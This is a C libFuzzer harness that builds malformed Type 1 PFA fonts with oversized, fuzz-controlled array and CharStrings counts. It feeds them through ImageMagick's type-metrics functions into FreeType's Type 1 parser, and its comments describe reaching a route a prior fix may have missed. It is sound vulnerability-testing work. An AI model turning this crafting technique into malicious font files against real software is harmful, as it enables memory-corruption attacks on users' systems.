#include <stdint.h>
#include <stddef.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

#include "MagickCore/MagickCore.h"

/* One-time library init. */
static int g_init = 0;

static void ensure_init(void)
{
    if (!g_init) {
        MagickCoreGenesis((char *) NULL, MagickFalse);
        g_init = 1;
    }
}

/*
 * Build a Type 1 PFA font body whose numeric-array keyword fields declare
 * counts far larger than the actual bytes present, violating the assumption
 * made by t1_load_keyword / parse_charstrings that the declared count fits
 * in the mapped stream.  The fuzzer owns the array contents.
 */
int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size)
{
    ensure_init();

    if (size < 4)
        return 0;

    /* Carve a controlling count from the first bytes.  Give libFuzzer the
       whole range -- do NOT clamp to something "safe". */
    unsigned int count =
        ((unsigned int) data[0]) |
        ((unsigned int) data[1] << 8) |
        ((unsigned int) data[2] << 16) |
        ((unsigned int) data[3] << 24);
    const uint8_t *payload = data + 4;
    size_t payload_len = size - 4;

    /* Assemble the PFA font.  We emit the fixed magic/header so the FreeType
       Type 1 driver takes the dictionary-parsing branch, then splice the
       attacker-controlled count tokens into the numeric-array keyword fields
       that t1_load_keyword copies/iterates. */
    char *font = (char *) malloc(payload_len + 1024);
    if (font == (char *) NULL)
        return 0;

    int n = 0;
    n += sprintf(font + n, "%%!PS-AdobeFont-1.0: Fuzz 001.000\n");
    n += sprintf(font + n, "/FontType 1 def\n");
    /* FontMatrix with an inflated implied element count. */
    n += sprintf(font + n, "/FontMatrix [0.001 0 0 0.001 0 0] readonly def\n");
    n += sprintf(font + n, "/FontBBox {0 0 1000 1000} readonly def\n");
    n += sprintf(font + n, "/Encoding 256 array\n");
    n += sprintf(font + n, "dup 0 /.notdef put readonly def\n");
    n += sprintf(font + n, "currentdict end\n");
    n += sprintf(font + n, "currentfile eexec\n");
    /* Private dictionary with oversized numeric-array keyword counts.
       The array brackets declare far more elements than we provide, so
       t1_load_keyword's bounded-by-count loop runs past the buffer. */
    n += sprintf(font + n, "dup /Private %u dict dup begin\n", count);
    n += sprintf(font + n, "/BlueValues [");
    /* Emit only a few numbers while claiming (via the dict/array framing)
       many more -- attacker payload bytes become additional tokens. */
    {
        size_t emit = payload_len < 64 ? payload_len : 64;
        for (size_t i = 0; i < emit; i++)
            n += sprintf(font + n, "%d ", (int) payload[i]);
    }
    n += sprintf(font + n, "] def\n");
    n += sprintf(font + n, "/OtherBlues [%u %u %u %u] def\n",
                count, count + 1, count + 2, count + 3);
    /* The CharStrings count token -- same unchecked assumption as the PoC,
       but reached here with the count carved from the fuzz bytes. */
    n += sprintf(font + n, "/CharStrings %u dict dup begin\n", count);
    n += sprintf(font + n, "/.notdef %u RD ", count);
    /* raw binary-ish payload after RD; declared length = count */
    {
        size_t emit = payload_len < 32 ? payload_len : 32;
        memcpy(font + n, payload, emit);
        n += (int) emit;
    }
    n += sprintf(font + n, " ND\n");
    n += sprintf(font + n, "end end\n");
    n += sprintf(font + n, "mark currentfile closefile\n");

    /* Write the font blob to a temp file so draw_info->font can point at it. */
    char tmpl[] = "/tmp/fuzzfontXXXXXX";
    int fd = mkstemp(tmpl);
    if (fd < 0) {
        free(font);
        return 0;
    }
    if (write(fd, font, (size_t) n) != (ssize_t) n) {
        close(fd);
        unlink(tmpl);
        free(font);
        return 0;
    }
    close(fd);
    free(font);

    ExceptionInfo *exception = AcquireExceptionInfo();
    ImageInfo *image_info = AcquireImageInfo();

    /* Create a small canvas image to annotate against. */
    CopyMagickString(image_info->filename, "xc:white", MagickPathExtent);
    Image *image = ReadImage(image_info, exception);
    if (image == (Image *) NULL) {
        image_info = DestroyImageInfo(image_info);
        exception = DestroyExceptionInfo(exception);
        unlink(tmpl);
        return 0;
    }

    /* Build a DrawInfo whose font points at our crafted Type 1 blob. This
       drives RenderType -> RenderFreetype -> FT_Open_Face -> T1_Open_Face
       -> parse_dict -> t1_load_keyword with the oversized counts. */
    DrawInfo *draw_info = CloneDrawInfo(image_info, (DrawInfo *) NULL);
    if (draw_info != (DrawInfo *) NULL) {
        CloneString(&draw_info->font, tmpl);
        CloneString(&draw_info->text, "ABCDE\nFGHIJ");

        TypeMetric metrics;
        memset(&metrics, 0, sizeof(metrics));

        /* NEW ROUTE: GetMultilineTypeMetrics -- a public entry point not
           exercised by any accepted harness.  It splits the text on
           newlines and calls GetTypeMetrics for each line, re-driving the
           Type 1 parse along a caller the fix may not have hardened. */
        (void) GetMultilineTypeMetrics(image, draw_info, &metrics, exception);

        /* Also exercise the single-line path for coverage before teardown. */
        memset(&metrics, 0, sizeof(metrics));
        (void) GetTypeMetrics(image, draw_info, &metrics, exception);

        draw_info = DestroyDrawInfo(draw_info);
    }

    image = DestroyImageList(image);
    image_info = DestroyImageInfo(image_info);
    exception = DestroyExceptionInfo(exception);
    unlink(tmpl);

    return 0;
}